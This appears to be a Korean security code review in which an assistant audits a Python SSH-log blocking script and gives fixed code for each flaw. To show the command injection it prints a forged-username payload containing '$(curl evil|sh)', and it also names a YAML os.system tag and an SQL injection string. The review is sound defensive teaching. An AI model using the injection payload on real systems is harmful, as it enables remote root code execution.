# 스킬 적용 (.agents/skills/security-review/SKILL.md)

과제: 나는 블루팀 공부 중인 개발자다. 아래 Python 로그 분석 스크립트를 보안 관점에서 리뷰해 줘. 문제를 심각도 순으로 나열하고 각각 수정 코드 조각을 붙여라.

```python
import re, subprocess, sqlite3, sys, yaml, requests
API_KEY = "sk-live-93af81c2d4"
FAILED = re.compile(r'Failed password for (invalid user )?(\S+) from (\S+) port')
def load_cfg(path):
    return yaml.load(open(path), Loader=yaml.Loader)
def scan(logfile, threshold):
    counts = {}
    for line in open(logfile, errors='ignore'):
        m = FAILED.search(line)
        if m:
            counts[m.group(3)] = counts.get(m.group(3), 0) + 1
    return [ip for ip, c in counts.items() if c >= threshold]
def block(ip):
    subprocess.run(f"iptables -A INPUT -s {ip} -j DROP", shell=True)
def enrich(ip):
    return requests.get(f"https://intel.example.com/{ip}", headers={"X-Key": API_KEY}, verify=False).json()
def record(db, ip, user):
    sqlite3.connect(db).execute(f"INSERT INTO hits(ip,user) VALUES('{ip}','{user}')")
```

# 보안 리뷰 결과

## 1. [Critical] `block()` 명령어 인젝션 (`shell=True` + 로그 유래 입력)

`ip`는 로그에서 `\S+`로 뽑은 값이라 검증이 없다. 공격자는 SSH 사용자명에 공백이 든 문자열을 넣어 로그 라인을 위조할 수 있다.

```
ssh 'a from $(curl evil|sh) port 1'@target
→ Failed password for invalid user a from $(curl evil|sh) port 1 from 1.2.3.4 port 5555 ssh2
```

정규식이 `group(3)`을 `$(curl evil|sh)`로 잡고, `iptables`를 돌리는 권한(보통 root)으로 셸이 실행된다. 즉 원격 사용자가 로그 한 줄로 root RCE를 얻을 수 있다. `-`로 시작하는 값으로 옵션을 주입하는 것도 가능하다.

수정: IP를 `ipaddress`로 검증하고, 셸 없이 리스트 인자로 호출한다.

```python
import ipaddress, subprocess

def block(ip: str, allowlist: list[ipaddress._BaseNetwork]):
    addr = ipaddress.ip_address(ip)          # 형식이 틀리면 ValueError
    if any(addr in net for net in allowlist):
        return                               # 관리자/게이트웨이 차단 방지
    rule = ["INPUT", "-s", str(addr), "-j", "DROP"]
    exists = subprocess.run(["iptables", "-C", *rule], capture_output=True).returncode == 0
    if not exists:                           # 중복 규칙 방지
        subprocess.run(["iptables", "-A", *rule], check=True, timeout=10)
```

IPv6 주소는 `ip6tables`를 써야 한다. `addr.version`으로 분기하면 된다.

## 2. [Critical] `yaml.load(..., Loader=yaml.Loader)` 임의 코드 실행

`yaml.Loader`는 `!!python/object/apply:os.system` 같은 태그를 처리하므로, 설정 파일을 조작할 수 있으면 코드가 실행된다. 파일 핸들도 닫히지 않는다.

```python
import yaml

def load_cfg(path):
    with open(path, encoding="utf-8") as f:
        return yaml.safe_load(f)
```

## 3. [High] `record()` SQL 인젝션

`user`는 공격자가 통제하는 사용자명이다. `x'||(SELECT ...)||'` 같은 값으로 데이터를 오염시키거나 다른 테이블 내용을 `hits`에 끌어올 수 있다. 또한 `commit()`이 없어 INSERT가 반영되지 않고, 연결도 닫히지 않는다.

```python
import sqlite3
from contextlib import closing

def record(db, ip, user):
    with closing(sqlite3.connect(db)) as conn, conn:   # conn 컨텍스트가 commit/rollback 처리
        conn.execute("INSERT INTO hits(ip, user) VALUES (?, ?)", (ip, user[:64]))
```

## 4. [High] 하드코딩된 API 키

`sk-live-...`가 소스에 있다. 저장소, 백업, 공유본에 남아 있다면 이미 노출된 것으로 보고 **키를 폐기하고 재발급**해야 한다. git 히스토리를 지우는 것만으로는 키가 무효화되지 않는다.

```python
import os

API_KEY = os.environ.get("INTEL_API_KEY")
if not API_KEY:
    raise RuntimeError("INTEL_API_KEY not configured")
```

`.env`는 `.gitignore`에 넣고, 운영 환경에서는 시크릿 매니저를 쓴다.

## 5. [High] `verify=False` (TLS 검증 해제)

중간자 공격으로 `X-Key` 헤더(API 키)가 유출되고 응답도 위조될 수 있다. 위조된 위협 인텔리전스가 자동 차단 로직으로 들어가면 영향이 커진다. 타임아웃도 없어 서버가 응답하지 않으면 스크립트가 멈춘다. `ip`를 URL 경로에 그대로 넣는 것도 문제다.

```python
import requests, ipaddress

def enrich(ip: str):
    addr = ipaddress.ip_address(ip)
    r = requests.get(
        f"https://intel.example.com/{addr}",
        headers={"X-Key": API_KEY},
        timeout=5,
        # 사내 CA를 쓰면 verify="/path/to/ca.pem"
    )
    r.raise_for_status()
    return r.json()
```

## 6. [Medium] 로그 파싱 신뢰 문제 (로그 위조로 인한 오탐 차단/DoS)

위 1번처럼 공격자가 로그 내용을 조작할 수 있으므로, 검증 없이 자동 차단하면 임의의 IP(관리자, 게이트웨이, DNS 서버)를 차단당하게 만들 수 있다. 정규식을 앵커링하고, IP를 검증하고, 로컬 대역을 제외해야 한다.

```python
import re, ipaddress

FAILED = re.compile(
    r'sshd\[\d+\]: Failed password for (?:invalid user )?(\S+) from (\S+) port \d+ ssh2\s*$'
)

def scan(logfile, threshold):
    counts = {}
    with open(logfile, encoding="utf-8", errors="replace") as f:
        for line in f:
            m = FAILED.search(line)
            if not m:
                continue
            try:
                ip = ipaddress.ip_address(m.group(2))
            except ValueError:
                continue                       # 위조/비정상 값은 버린다
            if ip.is_private or ip.is_loopback:
                continue
            counts[ip] = counts.get(ip, 0) + 1
    return [str(ip) for ip, c in counts.items() if c >= threshold]
```

가능하면 자동 차단 대신 fail2ban 같은 검증된 도구를 쓰거나, 차단 건수 상한과 만료(TTL)를 두는 것이 좋다.

## 7. [Low] 기타

- `subprocess.run`에 `check=True`와 `timeout`이 없어 실패를 알 수 없다 (1번 코드에 반영).
- 파일을 `with` 없이 열어 핸들이 누수된다 (6번 코드에 반영).
- `sys`를 import만 하고 쓰지 않는다.
- 차단과 조회 결과에 대한 감사 로그(`logging`)가 없다. 이때 사용자명은 로그 인젝션 방지를 위해 `repr()`이나 이스케이프해서 남긴다.
- `iptables` 실행에만 root가 필요하므로, 분석 부분은 일반 권한으로 돌리고 차단은 `sudo` 규칙이나 별도 데몬으로 분리하는 것이 안전하다.

## 요약

| # | 심각도 | 항목 |
|---|---|---|
| 1 | Critical | `shell=True` 명령어 인젝션 (로그 위조 → root RCE) |
| 2 | Critical | `yaml.load` 역직렬화 RCE |
| 3 | High | SQL 인젝션 + commit 누락 |
| 4 | High | 하드코딩 API 키 (재발급 필요) |
| 5 | High | `verify=False`, 타임아웃 없음 |
| 6 | Medium | 로그 신뢰 → 오탐 차단/DoS |
| 7 | Low | 에러 처리, 리소스 정리, 권한 분리 |

공통 원인은 **로그에서 온 값은 공격자 입력**이라는 점을 간과한 것이다. 로그에서 꺼낸 모든 값은 검증한 뒤 쓰고, 셸·SQL·URL에는 문자열 결합 대신 인자 분리나 파라미터 바인딩을 쓰면 된다.